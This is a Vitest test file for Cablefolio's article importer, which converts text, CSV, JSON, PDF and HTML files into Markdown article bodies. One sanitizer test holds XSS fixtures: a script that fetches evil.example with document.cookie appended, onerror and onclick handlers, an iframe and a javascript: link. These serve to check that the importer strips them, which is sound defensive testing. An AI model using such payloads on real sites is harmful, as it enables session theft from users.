// SPDX-FileCopyrightText: 2026 Randy Northrup and the Cablefolio contributors
// SPDX-License-Identifier: AGPL-3.0-only

import { describe, expect, it } from 'vitest';
import { parseArticle } from './article-body.ts';
import {
  decodeEntities,
  htmlToArticleBody,
  importExtensionOf,
  importFileToArticleBody,
  isImportableFilename,
  PDF_IMPORT_NOTE,
  TRUNCATED_IMPORT_NOTE,
} from './article-import.ts';
import { ARTICLE_BODY_MAX_LENGTH } from './constants.ts';

// Turning a file into an article body. Text and Markdown go in as they are; CSV
// and JSON are fenced so their shape survives; a PDF is honest that its text
// was not extracted; an unexpected file is refused rather than landing as a
// body silently.

describe('importExtensionOf and isImportableFilename', () => {
  it('reads the extension and accepts only the importable kinds', () => {
    expect(importExtensionOf('site.notes.MD')).toBe('md');
    expect(importExtensionOf('noext')).toBe('');
    expect(isImportableFilename('config.txt')).toBe(true);
    expect(isImportableFilename('photo.png')).toBe(false);
  });
});

describe('importFileToArticleBody', () => {
  it('imports text and Markdown as they are, normalizing line endings', () => {
    expect(importFileToArticleBody('run.md', '# Steps\r\n- one')).toEqual({
      body: '# Steps\n- one',
      note: '',
    });
    expect(importFileToArticleBody('notes.txt', 'plain').body).toBe('plain');
  });

  it('fences a CSV or JSON file so its columns and braces survive the Markdown reader', () => {
    expect(importFileToArticleBody('hosts.csv', 'name,ip\nsw,10.0.0.1')).toEqual({
      body: '```\nname,ip\nsw,10.0.0.1\n```\n',
      note: '',
    });
    expect(importFileToArticleBody('config.json', '{"a":1}').body).toContain('```\n{"a":1}\n```');
  });

  it('imports nothing from a PDF and says why', () => {
    expect(importFileToArticleBody('manual.pdf', null)).toEqual({
      body: '',
      note: PDF_IMPORT_NOTE,
    });
  });

  it('refuses an unimportable extension and a text file with no text', () => {
    expect(() => importFileToArticleBody('image.png', 'x')).toThrow(/cannot be imported/u);
    expect(() => importFileToArticleBody('notes.txt', null)).toThrow(/no text/u);
  });

  it('cuts an over-long file to the body limit and says so', () => {
    const long = 'a'.repeat(ARTICLE_BODY_MAX_LENGTH + 10);
    const result = importFileToArticleBody('big.txt', long);
    expect(result.body).toHaveLength(ARTICLE_BODY_MAX_LENGTH);
    expect(result.note).toBe(TRUNCATED_IMPORT_NOTE);
  });
});

describe('htmlToArticleBody', () => {
  it('turns an exported document into the editor’s Markdown: headings, lists, quotes, code, emphasis', () => {
    const html = [
      '<h1>Reboot order</h1>',
      '<p>Power down in <strong>this</strong> order, <em>never</em> the reverse:</p>',
      '<ol><li>Modem</li><li>Firewall<ul><li>Wait for the LED</li></ul></li><li>Core switch</li></ol>',
      '<h4>Deep heading</h4>',
      '<blockquote><p>Call the ISP first.</p></blockquote>',
      '<pre>show vlan brief\n  10 Staff</pre>',
      '<p>Run <code>ipconfig /all</code> to check.<br>Then reboot.</p>',
    ].join('\n');
    const { body, note } = htmlToArticleBody(html);
    expect(note).toBe('');
    expect(body).toBe(
      [
        '# Reboot order',
        '',
        'Power down in **this** order, *never* the reverse:',
        '',
        '1. Modem',
        '2. Firewall',
        '  - Wait for the LED',
        '3. Core switch',
        '',
        '### Deep heading',
        '',
        '> Call the ISP first.',
        '',
        '```',
        'show vlan brief',
        '  10 Staff',
        '```',
        '',
        'Run `ipconfig /all` to check.',
        'Then reboot.',
        '',
      ].join('\n'),
    );
    // The editor's own reader takes every block back as the kind it was written as.
    expect(parseArticle(body).map((block) => block.kind)).toEqual([
      'heading',
      'paragraph',
      'ordered',
      'heading',
      'quote',
      'code',
      'paragraph',
    ]);
  });

  it('drops everything that runs, contents and all, and keeps only words from the rest', () => {
    const html = [
      '<html><head><title>Hidden title</title><style>p{color:red}</style></head><body>',
      '<script>fetch("https://evil.example/" + document.cookie)</script>',
      '<p onclick="steal()">Visible <img src=x onerror="alert(1)" alt="rack photo"> text</p>',
      '<iframe src="https://evil.example"></iframe><object data="x.swf">fallback</object>',
      '<!-- a comment <script>alert(2)</script> -->',
      '<svg><script>alert(3)</script></svg><noscript>nothing</noscript>',
      '<p>Fine &amp; dandy &lt;b&gt;not bold&lt;/b&gt; &#8217; &#x2013; &unknown; &#0; &#99999999;</p>',
      '</body></html>',
    ].join('');
    const { body } = htmlToArticleBody(html);
    expect(body).toBe(
      'Visible [image: rack photo] text\n\nFine & dandy <b>not bold</b> ’ – &unknown;\n',
    );
    for (const gone of ['script', 'alert', 'evil', 'steal', 'onerror', 'Hidden title', 'color']) {
      expect(body).not.toContain(gone);
    }
  });

  it('reduces a table to a row per line and a link to its words with the address after them', () => {
    const html = [
      '<table><thead><tr><th>Port</th><th>VLAN</th></tr></thead>',
      '<tbody><tr><td>1</td><td>10 <b>Staff</b></td></tr><tr><td>2</td><td></td></tr></tbody></table>',
      '<p>See <a href="https://vendor.example/manual">the manual</a>, ',
      '<a href="https://vendor.example">https://vendor.example</a>, ',
      '<a href="javascript:alert(1)">not a link</a> and <a href="/local">local</a>.</p>',
    ].join('');
    expect(htmlToArticleBody(html).body).toBe(
      [
        'Port | VLAN',
        '1 | 10 Staff',
        '2',
        '',
        'See the manual (https://vendor.example/manual), https://vendor.example, not a link and local.',
        '',
      ].join('\n'),
    );
  });

  it('keeps text that only looks like markup, an unclosed element, and an empty page honest', () => {
    expect(htmlToArticleBody('5 < 6 and 7 > 3').body).toBe('5 < 6 and 7 > 3\n');
    expect(htmlToArticleBody('<p>Open <b>bold never closes').body).toBe(
      'Open **bold never closes\n',
    );
    expect(htmlToArticleBody('<script>only a script').body).toBe('');
    expect(htmlToArticleBody('').body).toBe('');
    expect(htmlToArticleBody(`<p>${'x'.repeat(ARTICLE_BODY_MAX_LENGTH + 10)}</p>`).note).toBe(
      TRUNCATED_IMPORT_NOTE,
    );
  });

  it('reads character references, and a .html file through the editor’s import', () => {
    expect(decodeEntities('&copy; &COPY; &#169; &#xA9;')).toBe('© © © ©');
    expect(isImportableFilename('runbook.html')).toBe(true);
    expect(importFileToArticleBody('runbook.htm', '<h2>Steps</h2><p>One</p>')).toEqual({
      body: '## Steps\n\nOne\n',
      note: '',
    });
  });
});
